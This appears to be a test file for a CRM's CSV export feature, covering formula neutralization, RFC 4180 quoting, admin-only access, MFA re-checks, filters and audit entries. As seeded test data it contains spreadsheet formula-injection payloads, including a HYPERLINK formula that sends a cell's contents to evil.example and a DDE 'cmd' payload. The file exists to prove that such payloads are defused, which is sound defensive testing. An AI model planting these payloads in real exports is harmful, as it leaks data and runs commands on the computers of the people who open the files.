// CRM CSV exports (§9.4 "Export CSV", §21.1 #4 and #9): the writer (RFC 4180, UTF-8 with
// a BOM, formulas neutralized, streamed from a cursor), and the three downloads: admin
// only, MFA re-checked after 15 minutes, limited by the CRM filter, and audited as
// crm.export_csv with the filter and the row count.

import { test, describe, before } from 'node:test';
import assert from 'node:assert/strict';
import { createTestApp } from '../helpers/app.js';
import { signedInCookie } from '../helpers/auth.js';

const { request, db } = await createTestApp();
const csv = await import('../../src/services/csv.js');
const crm = await import('../../src/services/crm.js');
const { spamReasonText } = await import('../../src/services/spam.js');

// ---------------------------------------------------------------------------------
// Helpers

/** A strict RFC 4180 reader: CRLF rows, quoted fields, and no stray line breaks. */
function parseCsv(text) {
  const rows = [];
  let row = [];
  let cell = '';
  let quoted = false;
  for (let i = 0; i < text.length; i += 1) {
    const ch = text[i];
    if (quoted) {
      if (ch === '"' && text[i + 1] === '"') {
        cell += '"';
        i += 1;
      } else if (ch === '"') {
        quoted = false;
      } else {
        cell += ch;
      }
    } else if (ch === '"' && cell === '') {
      quoted = true;
    } else if (ch === ',') {
      row.push(cell);
      cell = '';
    } else if (ch === '\r' && text[i + 1] === '\n') {
      row.push(cell);
      rows.push(row);
      row = [];
      cell = '';
      i += 1;
    } else {
      assert.ok(ch !== '\r' && ch !== '\n', `a line break outside quotes at character ${i}`);
      assert.ok(ch !== '"', `a quote inside an unquoted field at character ${i}`);
      cell += ch;
    }
  }
  assert.equal(quoted, false, 'every quoted field is closed');
  assert.equal(cell, '', 'the file ends with CRLF');
  assert.equal(row.length, 0, 'the file ends with CRLF');
  return rows;
}

/** A download as raw bytes, the BOM checked, then as objects keyed by the headings. */
function readFile(res) {
  const bytes = res.body;
  assert.ok(Buffer.isBuffer(bytes), 'the response body was kept as bytes');
  assert.deepEqual([...bytes.subarray(0, 3)], [0xef, 0xbb, 0xbf], 'starts with the UTF-8 BOM');
  const [header, ...rows] = parseCsv(bytes.toString('utf8').slice(1));
  for (const r of rows) assert.equal(r.length, header.length, 'every row has a cell per heading');
  return { header, rows: rows.map((r) => Object.fromEntries(header.map((h, i) => [h, r[i]]))) };
}

const bytes = (res, cb) => {
  const chunks = [];
  res.on('data', (c) => chunks.push(c));
  res.on('end', () => cb(null, Buffer.concat(chunks)));
};

/** A signed-in admin-site session and its CSRF token. */
async function session(roles) {
  const { id, cookie } = await signedInCookie(roles);
  const res = await request.get('/api/auth/session').set('Cookie', cookie).expect(200);
  return { id, cookie, csrf: res.body.csrfToken };
}

/** Make the session's last MFA check older than 15 minutes. */
async function staleMfa(userId) {
  await db.raw(`update "session" set sess = jsonb_set(sess::jsonb, '{mfaAt}', '0')::json where sess ->> 'userId' = ?`, [String(userId)]);
}

function download(who, path) {
  return request.post(path).set('Cookie', who.cookie).set('X-CSRF-Token', who.csrf).buffer(true).parse(bytes);
}

async function exportAudits() {
  return db('audit_log').where({ action: 'crm.export_csv' }).orderBy('id');
}

let seq = 0;
/** One inquiry through the real intake (services/crm.js), as the public form sends it. */
async function inquiry(fields) {
  seq += 1;
  return crm.receiveInquiry({
    type: 'other',
    name: `Person ${seq}`,
    email: `csv-${process.pid}-${seq}@example.org`,
    countryCode: 'US',
    pillarKeys: ['education'],
    supportKeys: ['funding'],
    message: `Message number ${seq}`,
    consent: true,
    sourcePage: '/contact',
    ...fields,
  });
}

// ---------------------------------------------------------------------------------
// The data: formula-shaped answers in every kind of field, two statuses, one inquiry
// long past the response limit, and suspected spam.

const formulaDonor = await inquiry({
  type: 'donor',
  name: '=HYPERLINK("https://evil.example/?"&A2,"Click")',
  phone: '+677 7412345',
  message: '\t=cmd|\' /C calc\'!A0',
  pillarKeys: ['education'],
});
const formulaBusiness = await inquiry({
  type: 'business',
  name: '@SUM(1+1)',
  organization: '+SUM(1,2)',
  role: '-Owner',
  message: '\r=1+1\r\nsecond line, with a comma and "quotes"',
  pillarKeys: ['jobs'],
});
// No comma or quote, so RFC 4180 would not quote it: the ";" is what a spreadsheet set
// to ";" would split at.
const contacted = await inquiry({ type: 'funder', name: 'Contacted Funder', organization: 'Water Trust Test;=HYPERLINK(CHAR(104)&B2)', role: 'Director', message: 'We fund water projects.\n-Rain tanks;@SUM(1)', pillarKeys: ['basic_needs'] });
await db('crm_records').where({ id: contacted.recordId }).update({ status: 'contacted' });
// Six weeks old and never answered: past 5 business days whatever the holidays.
await db('inquiries').where({ id: formulaDonor.inquiryId }).update({ submitted_at: db.raw(`now() - interval '42 days'`) });
const spam = await crm.receiveInquiry(
  { type: 'other', name: 'Spam Bot', email: `spam-${process.pid}@example.org`, countryCode: 'US', pillarKeys: ['education'], supportKeys: ['funding'], message: 'Buy now', consent: true, sourcePage: '/contact' },
  { spamReason: 'honeypot' },
);
assert.equal(spam.status, 'spam');

const admin = await session(['admin']);

// ---------------------------------------------------------------------------------

describe('the CSV writer (services/csv.js)', () => {
  test('cells that start like a formula get a leading apostrophe (=, +, -, @, tab, CR)', () => {
    for (const trigger of ['=', '+', '-', '@', '\t', '\r']) {
      assert.equal(csv.neutralizeFormula(`${trigger}1+1`), `'${trigger}1+1`, JSON.stringify(trigger));
    }
    for (const safe of ['', 'Hello', ' =1', "'=1", 'a=b', '1-2', 'x@y.org']) assert.equal(csv.neutralizeFormula(safe), safe, JSON.stringify(safe));
    // Numbers the app computed are not text a visitor typed.
    assert.equal(csv.csvCell(-5), '-5');
    assert.equal(csv.csvCell('-5'), "'-5");
  });

  test('RFC 4180 quoting, CRLF line ends, empty nulls and Yes/No', () => {
    assert.equal(csv.csvRow(['a', 'b,c', 'say "hi"', 'two\nlines', null, undefined, true, false, 12]), 'a,"b,c","say ""hi""","two\nlines",,,Yes,No,12\r\n');
    // Neutralized first, then quoted: the apostrophe sits inside the quotes.
    assert.equal(csv.csvCell('=A1,B1'), `"'=A1,B1"`);
    assert.equal(csv.csvCell('\r=1'), `"'\r'=1"`);
  });

  test('a formula after a semicolon or a line break gets an apostrophe too (a ";" spreadsheet starts a cell there)', () => {
    // Excel set to ";" splits each line at every ";", and honours a quote only at the
    // start of a piece, so quoting the field would not keep this in one cell.
    assert.equal(csv.csvCell('a;=1+1'), "a;'=1+1");
    assert.equal(csv.csvRow([12, 'Jane;=HYPERLINK(CHAR(104)&B2)', 'plain']), "12,Jane;'=HYPERLINK(CHAR(104)&B2),plain\r\n");
    assert.equal(csv.csvCell('Hello\n-bullet\r\n@x'), `"Hello\n'-bullet\r\n'@x"`);
    assert.equal(csv.csvCell('x;\t=1'), "x;'\t=1");
    // Only where a trigger follows: plain semicolons and line breaks are left alone.
    for (const safe of ['a;b', 'one; two', 'line one\r\nline two', 'a=b;c-d', '1;2']) assert.equal(csv.neutralizeFormula(safe), safe, JSON.stringify(safe));
  });

  test('a whole file: BOM, header, rows, parsed back exactly', async () => {
    const rows = [
      { id: 1, name: 'Mele, "Ana"', note: 'Line one\r\nLine two' },
      { id: 2, name: '=2+3', note: null },
    ];
    const text = await csv.toCsv([{ header: 'Number', key: 'id' }, { header: 'Name', key: 'name' }, { header: 'Note', value: (r) => r.note ?? '' }], rows);
    assert.ok(text.startsWith('﻿Number,Name,Note\r\n'));
    const parsed = parseCsv(text.slice(1));
    assert.deepEqual(parsed, [
      ['Number', 'Name', 'Note'],
      ['1', 'Mele, "Ana"', 'Line one\r\nLine two'],
      ['2', "'=2+3", ''],
    ]);
  });

  test('large files are written in chunks that join into one valid file', async () => {
    const many = Array.from({ length: 3000 }, (_, i) => ({ n: i, text: `row ${i}, with "quotes" and ünïcödé` }));
    const chunks = [];
    for await (const chunk of csv.csvChunks([{ header: 'n', key: 'n' }, { header: 'text', key: 'text' }], many)) chunks.push(chunk);
    assert.ok(chunks.length > 1, `streamed in several chunks (got ${chunks.length})`);
    const parsed = parseCsv(chunks.join('').slice(1));
    assert.equal(parsed.length, 3001);
    assert.deepEqual(parsed[3000], ['2999', 'row 2999, with "quotes" and ünïcödé']);
  });

  test('cursorRows reads a query through a cursor in batches, in order', async () => {
    const got = await db.transaction(async (trx) => {
      const out = [];
      const query = trx.select(trx.raw('g::int as n')).from(trx.raw('generate_series(1, ?) as g', [7])).orderBy('n');
      for await (const row of csv.cursorRows(trx, query, { batchSize: 3 })) out.push(row.n);
      return out;
    });
    assert.deepEqual(got, [1, 2, 3, 4, 5, 6, 7]);
  });

  test('download names are generated, never free text', () => {
    assert.equal(csv.csvFilename('srca-crm', 'records', '2026-12-01'), 'srca-crm-records-2026-12-01.csv');
    assert.throws(() => csv.csvFilename('a"b'));
    assert.throws(() => csv.csvFilename('a\r\nb'));
  });
});

describe('who can export (§4: admin only)', () => {
  for (const roles of [['viewer'], ['editor'], ['editor', 'viewer']]) {
    test(`${roles.join(' + ')}: the download is refused (403) and nothing is audited`, async () => {
      const who = await session(roles);
      const before = (await exportAudits()).length;
      for (const kind of ['records', 'contacts', 'inquiries']) {
        const res = await download(who, `/admin/crm/export/${kind}`);
        assert.equal(res.status, 403, kind);
        assert.doesNotMatch(String(res.headers['content-type']), /text\/csv/);
      }
      assert.equal((await exportAudits()).length, before);
    });

    test(`${roles.join(' + ')}: the confirmation page is refused (403)`, async () => {
      const who = await session(roles);
      await request.get('/admin/crm/export/records').set('Cookie', who.cookie).expect(403);
    });
  }

  test('a field-only account is refused', async () => {
    const who = await session(['field']);
    const res = await download(who, '/admin/crm/export/records');
    assert.equal(res.status, 403);
  });

  test('visitors are sent to sign in', async () => {
    const res = await request.get('/admin/crm/export/records?status=new').expect(303);
    assert.equal(res.headers.location, `/login?next=${encodeURIComponent('/admin/crm/export/records?status=new')}`);
  });

  test('the download needs the CSRF token', async () => {
    await request.post('/admin/crm/export/records').set('Cookie', admin.cookie).expect(403);
  });

  test('an unknown export is a 404', async () => {
    const res = await download(admin, '/admin/crm/export/notes');
    assert.equal(res.status, 404);
  });
});

describe('the MFA re-check (§9.4, §15)', () => {
  test('a stale check sends the download back through /mfa to the page it came from', async () => {
    const who = await session(['admin']);
    await staleMfa(who.id);
    const before = (await exportAudits()).length;
    const res = await request
      .post('/admin/crm/export/records?status=contacted')
      .set('Cookie', who.cookie)
      .set('X-CSRF-Token', who.csrf)
      .set('Host', '127.0.0.1')
      .set('Referer', 'http://127.0.0.1/admin/crm?status=contacted')
      .expect(303);
    assert.equal(res.headers.location, `/mfa?next=${encodeURIComponent('/admin/crm?status=contacted')}`);
    assert.equal((await exportAudits()).length, before, 'nothing exported, nothing audited');
  });

  test('a stale check sends the confirmation page through /mfa and back', async () => {
    const who = await session(['admin']);
    await staleMfa(who.id);
    const res = await request.get('/admin/crm/export/inquiries?awaiting=1').set('Cookie', who.cookie).expect(303);
    assert.equal(res.headers.location, `/mfa?next=${encodeURIComponent('/admin/crm/export/inquiries?awaiting=1')}`);
  });
});

describe('the three files', () => {
  let records;
  let contacts;
  let inquiries;
  before(async () => {
    const get = async (kind) => {
      const res = await download(admin, `/admin/crm/export/${kind}`);
      assert.equal(res.status, 200, `${kind}: ${res.status}`);
      assert.match(res.headers['content-type'], /^text\/csv; charset=utf-8/);
      assert.match(res.headers['content-disposition'], new RegExp(`^attachment; filename="srca-crm-${kind}-\\d{4}-\\d{2}-\\d{2}\\.csv"$`));
      assert.match(res.headers['cache-control'], /no-store/);
      return readFile(res);
    };
    records = await get('records');
    contacts = await get('contacts');
    inquiries = await get('inquiries');
  });

  test('every record, contact and inquiry except suspected spam', () => {
    const recordIds = records.rows.map((r) => Number(r['Record number'])).sort();
    assert.deepEqual(recordIds, [formulaDonor.recordId, formulaBusiness.recordId, contacted.recordId].sort());
    assert.equal(contacts.rows.length, 3);
    assert.deepEqual(inquiries.rows.map((r) => Number(r['Inquiry number'])).sort(), [formulaDonor.inquiryId, formulaBusiness.inquiryId, contacted.inquiryId].sort());
    assert.ok(!records.rows.some((r) => r.Name === 'Spam Bot'));
  });

  test('no cell a visitor typed can start a formula', () => {
    const triggers = ['=', '+', '-', '@', '\t', '\r'];
    for (const file of [records, contacts, inquiries]) {
      for (const row of file.rows) {
        for (const [heading, value] of Object.entries(row)) {
          assert.ok(!triggers.includes(value[0]), `${heading}: ${JSON.stringify(value)}`);
          // Nor right after a ";" or a line break, where a ";" spreadsheet starts a cell.
          assert.doesNotMatch(value, /[;\r\n][=+\-@\t]/, `${heading}: ${JSON.stringify(value)}`);
        }
      }
    }
    const donor = records.rows.find((r) => Number(r['Record number']) === formulaDonor.recordId);
    assert.equal(donor.Name, `'=HYPERLINK("https://evil.example/?"&A2,"Click")`);
    assert.equal(donor['Main contact phone'], "'+677 7412345");
    const business = records.rows.find((r) => Number(r['Record number']) === formulaBusiness.recordId);
    assert.equal(business.Name, "'+SUM(1,2)");
    const role = contacts.rows.find((r) => Number(r['Record number']) === formulaBusiness.recordId);
    assert.equal(role.Name, "'@SUM(1+1)");
    assert.equal(role['Role or title'], "'-Owner");
    const messages = Object.fromEntries(inquiries.rows.map((r) => [Number(r['Inquiry number']), r.Message]));
    assert.equal(messages[formulaDonor.inquiryId], "'\t=cmd|' /C calc'!A0");
    // The line break stays inside one cell.
    assert.equal(messages[formulaBusiness.inquiryId], `'\r'=1+1\r\nsecond line, with a comma and "quotes"`);
    assert.equal(messages[contacted.inquiryId], "We fund water projects.\n'-Rain tanks;'@SUM(1)");
    const funder = records.rows.find((r) => Number(r['Record number']) === contacted.recordId);
    assert.equal(funder.Name, "Water Trust Test;'=HYPERLINK(CHAR(104)&B2)");
    assert.equal(inquiries.rows.find((r) => Number(r['Inquiry number']) === formulaBusiness.inquiryId)['Organization and role'], "'+SUM(1,2), -Owner");
  });

  test('plain-language columns: status words, Yes/No, the overdue flag', () => {
    const funder = records.rows.find((r) => Number(r['Record number']) === contacted.recordId);
    assert.equal(funder.Status, 'Contacted');
    assert.equal(funder.Type, 'Funder');
    assert.equal(funder['Person or organization'], 'Organization');
    assert.equal(funder['Areas of work they asked about'], 'Basic human needs');
    assert.equal(funder['Waiting too long for a reply'], 'No');
    assert.equal(funder.Example, 'No');
    assert.match(funder['Last activity'], /^\d{4}-\d{2}-\d{2} \d{2}:\d{2}$/);
    const donor = records.rows.find((r) => Number(r['Record number']) === formulaDonor.recordId);
    assert.equal(donor['Waiting too long for a reply'], 'Yes');
    assert.ok(!inquiries.header.some((h) => /ip/i.test(h) && /hash/i.test(h)), 'no hashed IP column');
  });
});

describe('the current filter is respected', () => {
  test('status: only that status, in all three files', async () => {
    const files = {};
    for (const kind of ['records', 'contacts', 'inquiries']) {
      const res = await download(admin, `/admin/crm/export/${kind}?status=contacted`);
      assert.equal(res.status, 200);
      files[kind] = readFile(res).rows;
    }
    assert.deepEqual(files.records.map((r) => Number(r['Record number'])), [contacted.recordId]);
    assert.deepEqual(files.contacts.map((r) => Number(r['Record number'])), [contacted.recordId]);
    assert.deepEqual(files.inquiries.map((r) => Number(r['Inquiry number'])), [contacted.inquiryId]);
  });

  test('awaiting response only: the inquiry past the limit', async () => {
    const res = await download(admin, '/admin/crm/export/inquiries?awaiting=1');
    assert.deepEqual(readFile(res).rows.map((r) => Number(r['Inquiry number'])), [formulaDonor.inquiryId]);
  });

  test('type, pillar, search and owner', async () => {
    const ids = async (qs) => readFile(await download(admin, `/admin/crm/export/records?${qs}`)).rows.map((r) => Number(r['Record number']));
    assert.deepEqual(await ids('type=business'), [formulaBusiness.recordId]);
    assert.deepEqual(await ids('pillar=jobs'), [formulaBusiness.recordId]);
    assert.deepEqual(await ids('q=water+trust'), [contacted.recordId]);
    assert.deepEqual(await ids('q=%25'), [], 'a % in the search text is matched literally');
    await db('crm_records').where({ id: formulaBusiness.recordId }).update({ owner_id: admin.id });
    assert.deepEqual(await ids('owner=me'), [formulaBusiness.recordId]);
    assert.deepEqual((await ids('owner=none')).sort(), [formulaDonor.recordId, contacted.recordId].sort());
    await db('crm_records').where({ id: formulaBusiness.recordId }).update({ owner_id: null });
  });

  test('date range: inquiries received in it', async () => {
    const old = new Date(Date.now() - 42 * 24 * 3600 * 1000);
    const day = (d) => d.toISOString().slice(0, 10);
    const from = day(new Date(old.getTime() - 3 * 24 * 3600 * 1000));
    const to = day(new Date(old.getTime() + 3 * 24 * 3600 * 1000));
    const res = await download(admin, `/admin/crm/export/inquiries?from=${from}&to=${to}`);
    assert.deepEqual(readFile(res).rows.map((r) => Number(r['Inquiry number'])), [formulaDonor.inquiryId]);
  });

  test('the Spam filter exports suspected spam only', async () => {
    const res = await download(admin, '/admin/crm/export/inquiries?spam=1');
    const rows = readFile(res).rows;
    assert.deepEqual(rows.map((r) => Number(r['Inquiry number'])), [spam.inquiryId]);
    assert.equal(rows[0]['Suspected spam'], 'Yes');
    assert.equal(rows[0]['Why it looks like spam'], crm.spamReasonForStaff(spamReasonText('honeypot')), 'the sentence the record page shows');
    assert.doesNotMatch(rows[0]['Why it looks like spam'], /^honeypot:/, 'not the stored rule name');
  });

  test('the Records file holds exactly the rows the CRM list shows (crm.listRecords)', async () => {
    await db('crm_records').where({ id: formulaDonor.recordId }).update({ owner_id: admin.id });
    for (const qs of ['', 'status=contacted', 'awaiting=1', 'owner=me', 'pillar=education', 'q=sum', 'type=funder&status=new']) {
      const list = await crm.listRecords(Object.fromEntries(new URLSearchParams(qs)), { user: { id: admin.id } });
      const file = readFile(await download(admin, `/admin/crm/export/records${qs ? `?${qs}` : ''}`)).rows.map((r) => Number(r['Record number']));
      assert.deepEqual(file, list.rows.map((r) => r.id), `filter "${qs}": same rows, same order`);
    }
    await db('crm_records').where({ id: formulaDonor.recordId }).update({ owner_id: null });
  });

  test('values that do not parse are dropped, as on the CRM list', async () => {
    const res = await download(admin, '/admin/crm/export/records?status=bogus&owner=abc&from=yesterday');
    assert.equal(readFile(res).rows.length, 3);
  });
});

describe('the audit entry (§9.4, §15)', () => {
  test('crm.export_csv with the filter and the row count, by the admin', async () => {
    const before = (await exportAudits()).length;
    const res = await download(admin, '/admin/crm/export/contacts?status=contacted&q=water');
    assert.equal(res.status, 200);
    const rows = await exportAudits();
    assert.equal(rows.length, before + 1);
    const entry = rows.at(-1);
    assert.equal(entry.actor_user_id, admin.id);
    assert.equal(entry.entity_type, 'crm_export');
    assert.equal(entry.entity_id, 'contacts');
    assert.equal(entry.after.export, 'contacts');
    assert.equal(entry.after.filter.status, 'contacted');
    assert.equal(entry.after.filter.q, 'water');
    assert.equal(entry.after.filter.spam, false);
    assert.equal(entry.after.rowCount, readFile(res).rows.length);
    assert.equal(entry.after.rowCount, 1);
    assert.ok(entry.request_id, 'tied to the request');
  });
});

describe('"waiting too long" is the shared business-day rule (services/holidays.js)', () => {
  test('an unanswered inquiry just before the cut-off is overdue, just after is not', async () => {
    const { responseOverdueCutoff } = await import('../../src/services/holidays.js');
    const { submittedBefore } = await responseOverdueCutoff();
    const late = await inquiry({ name: 'Just late', message: 'Received a minute before the cut-off.' });
    const onTime = await inquiry({ name: 'Just in time', message: 'Received a minute after the cut-off.' });
    await db('inquiries').where({ id: late.inquiryId }).update({ submitted_at: new Date(submittedBefore.getTime() - 60_000) });
    await db('inquiries').where({ id: onTime.inquiryId }).update({ submitted_at: new Date(submittedBefore.getTime() + 60_000) });
    const ids = readFile(await download(admin, '/admin/crm/export/inquiries?awaiting=1')).rows.map((r) => Number(r['Inquiry number']));
    assert.ok(ids.includes(late.inquiryId), 'just before the cut-off: overdue');
    assert.ok(!ids.includes(onTime.inquiryId), 'just after the cut-off: still in time');
    // A logged call or reply (first_staff_response_at) clears it.
    await db('inquiries').where({ id: late.inquiryId }).update({ first_staff_response_at: db.fn.now() });
    const after = readFile(await download(admin, '/admin/crm/export/inquiries?awaiting=1')).rows.map((r) => Number(r['Inquiry number']));
    assert.ok(!after.includes(late.inquiryId), 'answered: no longer overdue');
  });
});

describe('the confirmation page (§9.4 "a confirmation dialog states the row count")', () => {
  test('states the count and the filter, and its button downloads that file', async () => {
    const page = await request.get('/admin/crm/export/records?status=contacted&page=2').set('Cookie', admin.cookie).expect(200);
    assert.match(page.text, /The file will have 1 record\./);
    assert.match(page.text, /Filter: status Contacted\./);
    const form = /<form method="post" action="([^"]+)">([\s\S]*?)<\/form>/.exec(page.text);
    assert.ok(form, 'a form to download with');
    const action = form[1].replace(/&amp;/g, '&');
    assert.equal(action, '/admin/crm/export/records?status=contacted');
    // The download leaves the person on this page, so the way back names the list.
    assert.match(form[2], /<a class="button" href="\/admin\/crm\?status=contacted">Back to the CRM list<\/a>/);
    const token = /name="_csrf" value="([^"]+)"/.exec(form[2])[1];
    const res = await request.post(action).set('Cookie', admin.cookie).type('form').send({ _csrf: token }).buffer(true).parse(bytes).expect(200);
    assert.deepEqual(readFile(res).rows.map((r) => Number(r['Record number'])), [contacted.recordId]);
  });

  test('an empty result says the file will only have headings', async () => {
    const page = await request.get('/admin/crm/export/inquiries?type=university').set('Cookie', admin.cookie).expect(200);
    assert.match(page.text, /No inquiries match this filter/);
  });
});
